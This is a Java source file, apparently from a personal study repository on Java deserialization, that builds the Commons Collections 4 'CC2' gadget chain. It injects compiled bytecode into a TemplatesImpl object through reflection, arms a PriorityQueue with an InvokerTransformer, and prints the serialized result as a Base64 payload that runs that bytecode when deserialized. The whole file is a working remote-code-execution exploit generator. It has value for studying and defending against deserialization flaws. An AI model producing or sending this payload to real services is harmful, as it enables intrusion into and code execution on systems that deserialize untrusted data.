package CC2;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;

import org.apache.commons.codec.binary.Base64;
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.ChainedTransformer;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.functors.InstantiateTransformer;
import org.apache.commons.collections4.functors.InvokerTransformer;
import utils.Deserializer;
import utils.Serializer;

import javax.xml.transform.Templates;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Comparator;
import java.util.PriorityQueue;
//特点没有用到ChainedTransformer数组
public class CC2 {
    public static void main(String[] args) throws Exception{
        TemplatesImpl templates = new TemplatesImpl();

        Field nameField = templates.getClass().getDeclaredField("_name");
        nameField.setAccessible(true);
        nameField.set(templates,"aaa");

        byte[]code = Files.readAllBytes(Paths.get("/Users/zhangmingyu/developer/MyRepository/JavaUnserialLearning/target/classes/CC3/Eval.class"));
        byte[][] codes = {code};
        Field bytecodesField = templates.getClass().getDeclaredField("_bytecodes");
        bytecodesField.setAccessible(true);
        bytecodesField.set(templates,codes);

        Field tfactoryField = templates.getClass().getDeclaredField("_tfactory");
        tfactoryField.setAccessible(true);
        tfactoryField.set(templates,new TransformerFactoryImpl());

//        templates.newTransformer();
        InvokerTransformer invokerTransformer = new InvokerTransformer("newTransformer",null,null);
//        invokerTransformer.transform(templates);


        TransformingComparator transformingComparator = new TransformingComparator(new ConstantTransformer(1));
//        transformingComparator.compare(templates,2);
        PriorityQueue priorityQueue = new PriorityQueue(transformingComparator);

        priorityQueue.add(templates);
        priorityQueue.add(2);
        Field transformerField = transformingComparator.getClass().getDeclaredField("transformer");
        transformerField.setAccessible(true);
        transformerField.set(transformingComparator,invokerTransformer);


        byte[] serialize = Serializer.serialize(priorityQueue);
        String base64Encoded = Base64.encodeBase64String(serialize);
        System.out.println("Base64 Payload:\n" + base64Encoded);
        Object deserialize = Deserializer.deserialize(serialize);
        System.out.println(deserialize);

    }
}
